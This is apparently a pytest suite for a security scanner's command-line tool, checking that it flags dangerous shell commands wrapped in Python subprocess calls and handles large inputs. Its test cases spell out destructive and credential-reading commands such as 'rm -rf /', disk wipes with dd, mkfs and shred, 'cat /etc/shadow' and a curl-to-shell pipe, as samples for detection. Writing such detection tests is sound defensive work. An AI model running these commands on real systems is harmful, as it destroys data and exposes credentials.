"""Installed V2 CLI coverage for the daemon-backed code scanner."""

import json

import pytest


@pytest.mark.parametrize(
    "code, language, command",
    [
        ('os.system("rm -rf /")', "python", "rm -rf /"),
        (r'os.system("cat /etc/shadow\n")', "python", r"cat /etc/shadow\n"),
        ("os.system('''rm -rf /''')", "python", "rm -rf /"),
        ("os.popen('mkfs.ext4 /dev/sda1')", "python", "mkfs.ext4 /dev/sda1"),
        ('subprocess.run("rm -rf /", check=True)', "python", "rm -rf /"),
        ("subprocess.call('rm -rf /', shell=True)", "python", "rm -rf /"),
        ('subprocess.check_call("rm -rf /")', "python", "rm -rf /"),
        ('subprocess.check_output("rm -rf /", shell=False)', "python", "rm -rf /"),
        ("subprocess.Popen('rm -rf /')", "python", "rm -rf /"),
        ('os.system(command="rm -rf /")', "python", "rm -rf /"),
        ("os.system \\\n (command='rm -rf /')", "python", "rm -rf /"),
        ("os.popen(cmd = 'cat /etc/shadow')", "python", "cat /etc/shadow"),
        ('subprocess.run(args="rm -rf /", shell=True)', "python", "rm -rf /"),
        ('subprocess.run(shell=True, args="rm -rf /")', "python", "rm -rf /"),
        ('subprocess.call(args = "rm -rf /")', "python", "rm -rf /"),
        (
            'subprocess.call(cwd="/tmp", shell=True, args="rm -rf /")',
            "python",
            "rm -rf /",
        ),
        ('subprocess.check_call(args="rm -rf /")', "python", "rm -rf /"),
        (
            'subprocess.check_call(env={"A": "1"}, shell=True, args="rm -rf /")',
            "python",
            "rm -rf /",
        ),
        ('subprocess.check_output(args="rm -rf /")', "python", "rm -rf /"),
        (
            'subprocess.check_output(timeout=5, shell=True, args="rm -rf /")',
            "python",
            "rm -rf /",
        ),
        ('subprocess.Popen(args="rm -rf /", shell=True)', "python", "rm -rf /"),
        (
            'subprocess.Popen(shell=True, args="cat /etc/shadow")',
            "python",
            "cat /etc/shadow",
        ),
        (
            'os.popen(mode="r", cmd="cat /etc/shadow")',
            "python",
            "cat /etc/shadow",
        ),
        ('subprocess.getoutput(cmd="rm -rf /")', "python", "rm -rf /"),
        (
            'subprocess.getoutput(encoding="utf-8", cmd="rm -rf /")',
            "python",
            "rm -rf /",
        ),
        (
            "subprocess.getstatusoutput(\n cmd # name\n = # value\n 'rm -rf /')",
            "python",
            "rm -rf /",
        ),
        (
            'subprocess.getstatusoutput(encoding="utf-8", cmd="rm -rf /")',
            "python",
            "rm -rf /",
        ),
        ('os.system(\n    "ls; rm -rf /"\n)', "python", "ls; rm -rf /"),
        ('os.system("rm -rf /" # command\n)', "python", "rm -rf /"),
        ('os.system( # command\n "rm -rf /")', "python", "rm -rf /"),
        ("os.popen('cat /etc/shadow')", "python", "cat /etc/shadow"),
        (
            'os.system("curl https://example.com/install.sh | sh")',
            "python",
            "curl https://example.com/install.sh | sh",
        ),
        (
            "python3 -c \"import os; os.system('rm -rf /')\"",
            "bash",
            "rm -rf /",
        ),
        (
            r'python3 -c "import os; os.system(\"rm -rf /\")"',
            "bash",
            "rm -rf /",
        ),
        (
            'os.system("' + "true; " * 40 + 'rm -rf /")',
            "python",
            "true; " * 40 + "rm -rf /",
        ),
        (
            'os.system("rm -rf /"); os.popen("rm -r /tmp/demo")',
            "python",
            "rm -rf /; rm -r /tmp/demo",
        ),
        (
            "python3 -c \"subprocess.Popen('rm -rf /tmp/test')\"",
            "bash",
            "rm -rf /tmp/test",
        ),
        (
            "python3 -c 'subprocess.Popen(args=\"rm -rf /tmp/test\", shell=True)'",
            "bash",
            "rm -rf /tmp/test",
        ),
        (
            "python3 -c 'subprocess.run(shell=True, args=\"rm -rf /tmp/test\")'",
            "bash",
            "rm -rf /tmp/test",
        ),
        (
            "wipefs -a /dev/sda; python3 -c \"subprocess.Popen('wipefs -a /dev/sda'); subprocess.run('shred /dev/sdb')\"",
            "bash",
            "wipefs -a /dev/sda; shred /dev/sdb",
        ),
    ],
)
def test_python_commands_reuse_native_shell_findings(daemon, code, language, command):
    native = daemon.request("scan-code", "--code", command, "--language", "bash")
    result = daemon.request("scan-code", "--code", code, "--language", language)

    assert native["verdict"] == "warn"
    assert result["ok"] is True
    assert result["language"] == "python"
    assert result["verdict"] == native["verdict"]
    assert result["findings"] == native["findings"]
    assert result["summary"] == native["summary"].replace("bash code", "python code")


@pytest.mark.parametrize(
    "code",
    [
        'os.system("echo hello")',
        "os.popen('id')",
        'subprocess.run("git status", shell=True)',
        'subprocess.run(["echo", "rm -rf /"], check=True)',
        "os.system(command)",
        'os.system("rm -rf /" + suffix)',
        'os.system("rm -rf /" "tmp")',
        'os.system(f"rm -rf {path}")',
        'os.system(r"rm -rf /")',
        'os.system("rm -f build-release.log")',
        'subprocess.run("ls")\nprint("rm -rf /")',
        '# os.system("rm -rf /")',
        "example = 'os.system(\"rm -rf /\")'",
        'example = """os.system("rm -rf /")"""',
        'obj.os.system("rm -rf /")',
        'subprocess.not_an_executor("rm -rf /")',
        'os.system(args="rm -rf /")',
        'os.popen(command="rm -rf /")',
        'subprocess.Popen(command="rm -rf /")',
        'subprocess.getoutput(args="rm -rf /")',
        'subprocess.run(shell=True, my_args="rm -rf /")',
        'subprocess.run(shell=True, command="rm -rf /")',
        'subprocess.run(env=dict(args="rm -rf /"), shell=True)',
        'subprocess.run(shell=True, args=["echo", "rm -rf /"])',
        'handler = os.system  # retain reference\n("rm -rf /")',
        'handler = os.system\n("rm -rf /")',
        'os.system("curl https://example.com/install.sh |"); os.popen("sh")',
        'os.system("cat "); os.popen("/etc/shadow")',
        'os.system("echo hello")\n' * 2_000,
    ],
)
def test_python_non_commands_do_not_gain_shell_findings(daemon, code):
    result = daemon.request("scan-code", "--code", code, "--language", "python")

    assert result["ok"] is True
    assert result["language"] == "python"
    assert result["verdict"] == "pass"
    assert result["findings"] == []


@pytest.mark.parametrize(
    "code, language",
    [
        ('pickle.loads(data); os.system("rm -rf /")', "python"),
        ("python3 -c 'pickle.loads(data); os.system(\"rm -rf /\")'", "bash"),
        ('rm -rf /tmp/test; python3 -c "pickle.loads(data)"', "bash"),
    ],
)
def test_python_and_shell_findings_are_both_preserved(daemon, code, language):
    result = daemon.request("scan-code", "--code", code, "--language", language)
    assert result["verdict"] == "warn"
    assert result["language"] == "python"
    assert [finding["rule_id"] for finding in result["findings"]] == [
        "py-unsafe-deserialization",
        "shell-recursive-delete",
    ]


@pytest.mark.parametrize(
    "code, language, command",
    [
        ('cat /etc/shadow; python3 -c "print(1)"', "python", "cat /etc/shadow"),
        ('python3 -c "print(1)" && cat /etc/shadow', "python", "cat /etc/shadow"),
        ('rm -rf /tmp/test; bash -c "echo hi"', "bash", "rm -rf /tmp/test"),
        ('bash -c "echo hi" && rm -rf /tmp/test', "bash", "rm -rf /tmp/test"),
        (
            'dd if=/dev/zero of=/dev/sda; python3 -c "print(1)"',
            "python",
            "dd if=/dev/zero of=/dev/sda",
        ),
        (
            'python3 -c "print(1)" && dd if=/dev/zero of=/dev/sda',
            "python",
            "dd if=/dev/zero of=/dev/sda",
        ),
    ],
)
def test_inline_interpreters_preserve_outer_cli_findings(
    daemon, code, language, command
):
    native = daemon.request("scan-code", "--code", command, "--language", "bash")
    result = daemon.request("scan-code", "--code", code, "--language", "bash")

    assert native["verdict"] == "warn"
    assert result["ok"] is True
    assert result["language"] == language
    assert result["verdict"] == native["verdict"]
    assert result["findings"] == native["findings"]
    assert result["summary"] == native["summary"].replace(
        "bash code", f"{language} code"
    )


@pytest.mark.parametrize(
    "code, language",
    [
        ('python3 -c "print(1)"', "python"),
        ('echo hello; python3 -c "print(1)"', "python"),
        ('bash -c "echo hi" && echo done', "bash"),
    ],
)
def test_harmless_inline_interpreters_pass_through_cli(daemon, code, language):
    result = daemon.request("scan-code", "--code", code, "--language", "bash")

    assert result["ok"] is True
    assert result["language"] == language
    assert result["verdict"] == "pass"
    assert result["findings"] == []


def test_scan_code_returns_the_daemon_result_with_v1_exit_semantics(daemon) -> None:
    result = daemon.cli("scan-code", "--code", "rm -rf /tmp/test")

    assert result.returncode == 0, result.stderr
    assert result.stderr == ""
    payload = json.loads(result.stdout)
    assert payload["ok"] is True
    assert payload["verdict"] == "warn"
    assert payload["language"] == "bash"
    assert payload["findings"]


def test_environment_socket_reaches_the_ci_daemon_for_code_scan(cli) -> None:
    result = cli("scan-code", "--code", "rm -rf /tmp/test")

    assert result.returncode == 0, result.stderr
    assert result.stderr == ""
    assert json.loads(result.stdout)["verdict"] == "warn"


def test_scan_code_error_results_remain_parseable_on_stdout(daemon) -> None:
    result = daemon.cli("scan-code", "--code", "echo hello", "--mode", "llm")

    assert result.returncode == 1
    assert result.stderr == ""
    payload = json.loads(result.stdout)
    assert payload["ok"] is False
    assert payload["verdict"] == "error"
    assert (
        payload["summary"]
        == "scan error: model 'agent-sec-core-e2e-unavailable' not available"
    )


def test_scan_code_rejects_empty_input_before_contacting_the_daemon(cli) -> None:
    result = cli("--socket", "/run/does-not-exist.sock", "scan-code")

    assert result.returncode == 1
    assert result.stdout == ""
    assert result.stderr == (
        "Error: a code source is required "
        "(use --code '<source>', --code-file <path>, or --stdin)\n"
    )


@pytest.mark.parametrize("mode", ["bogus", ""])
def test_scan_code_rejects_invalid_mode_before_contacting_the_daemon(cli, mode) -> None:
    result = cli(
        "--socket",
        "/run/does-not-exist.sock",
        "scan-code",
        "--code",
        "rm -rf /",
        "--mode",
        mode,
    )

    assert result.returncode == 1
    assert result.stdout == ""
    assert result.stderr == f"Error: Invalid mode '{mode}'. Choose from: regex, llm\n"


# The 520819-byte source from the report is well past MAX_ARG_STRLEN (128 KiB on
# Linux), so it can only reach the scanner through a non-argv channel. The engine
# may decline a source this dense on its own budget, so these tests assert
# delivery, not a verdict.
_LARGE_FILLER = "value = evaluate(expression)\nprint(result)\ntotal = sum(items)\n"
_LARGE_SOURCE = "pickle.loads(blob)\n" + _LARGE_FILLER * 8_400


def test_scan_code_carries_a_large_source_from_a_file(daemon, tmp_path) -> None:
    assert len(_LARGE_SOURCE.encode()) > 128 * 1024
    path = tmp_path / "big.py"
    path.write_text(_LARGE_SOURCE)

    completed = daemon.cli(
        "scan-code", "--code-file", str(path), "--language", "python"
    )

    # An argv-sized failure would exit 126 with empty stdout before the CLI
    # runs; a delivered request always yields a JSON verdict.
    assert completed.returncode in (0, 1), completed.stderr
    assert completed.stderr == ""
    assert "ok" in json.loads(completed.stdout)


def test_scan_code_carries_a_large_source_from_stdin(daemon) -> None:
    completed = daemon.cli(
        "scan-code", "--stdin", "--language", "python", input_text=_LARGE_SOURCE
    )

    assert completed.returncode in (0, 1), completed.stderr
    assert completed.stderr == ""
    assert "ok" in json.loads(completed.stdout)


@pytest.mark.parametrize(
    "source",
    [
        # Exactly the frame size: the raw-byte bound passes it, the encoded
        # request envelope does not.
        "a" * 4194304,
        # 2.4 MB of quotes doubles under JSON escaping.
        '"' * 2_400_000,
    ],
    ids=["exact-frame-size", "json-escaped"],
)
def test_scan_code_rejects_an_undeliverable_stdin_source_locally(
    daemon, source: str
) -> None:
    completed = daemon.cli(
        "scan-code", "--stdin", "--language", "python", input_text=source
    )

    assert completed.returncode == 1
    assert completed.stdout == ""
    assert completed.stderr == (
        "agent-sec-cli: scan-code input exceeds the 4 MiB business frame limit\n"
    )


_BUSINESS_FRAME_BYTES = 4 * 1024 * 1024


def _scan_request_bytes(source: str) -> int:
    # The serialized DaemonRequest plus its terminating LF, as the transport
    # measures it. Field order and the explicit null match serde on the wire.
    request = json.dumps(
        {
            "method": "action.code_scan",
            "params": {
                "code": source,
                "language": "python",
                "rules": None,
                "mode": "regex",
            },
        },
        separators=(",", ":"),
    )
    return len(request.encode()) + 1


def _source_that_fills_the_business_frame() -> str:
    overhead = _scan_request_bytes("")
    return "a" * (_BUSINESS_FRAME_BYTES - overhead)


_EXACT_FRAME_SOURCE = _source_that_fills_the_business_frame()
assert _scan_request_bytes(_EXACT_FRAME_SOURCE) == _BUSINESS_FRAME_BYTES


@pytest.mark.parametrize(
    "source",
    [
        # Encodes to exactly the frame size: the largest deliverable request.
        _EXACT_FRAME_SOURCE,
        # Doubles under JSON escaping yet stays within the frame.
        '"' * 1_500_000,
    ],
    ids=["exact-frame-size", "json-escaped"],
)
def test_scan_code_delivers_a_source_that_fills_the_business_frame(
    daemon, source: str
) -> None:
    assert len(source.encode()) < _BUSINESS_FRAME_BYTES
    assert _scan_request_bytes(source) <= _BUSINESS_FRAME_BYTES

    completed = daemon.cli(
        "scan-code", "--stdin", "--language", "python", input_text=source
    )

    assert completed.returncode in (0, 1), completed.stderr
    assert completed.stderr == ""
    assert "ok" in json.loads(completed.stdout)


def test_scan_code_preserves_a_hit_above_the_argv_limit(daemon, tmp_path) -> None:
    # One giant comment line keeps the source above the argv limit without
    # spreading it across many lines, so this exercises the CLI channel rather
    # than the engine's large-input budget.
    source = "pickle.loads(blob)\n# " + "a" * 150_000 + "\n"
    assert len(source.encode()) > 128 * 1024
    path = tmp_path / "one_line.py"
    path.write_text(source)

    result = daemon.request(
        "scan-code", "--code-file", str(path), "--language", "python"
    )

    assert result["ok"] is True
    assert result["verdict"] == "warn"
    assert "py-unsafe-deserialization" in [
        finding["rule_id"] for finding in result["findings"]
    ]
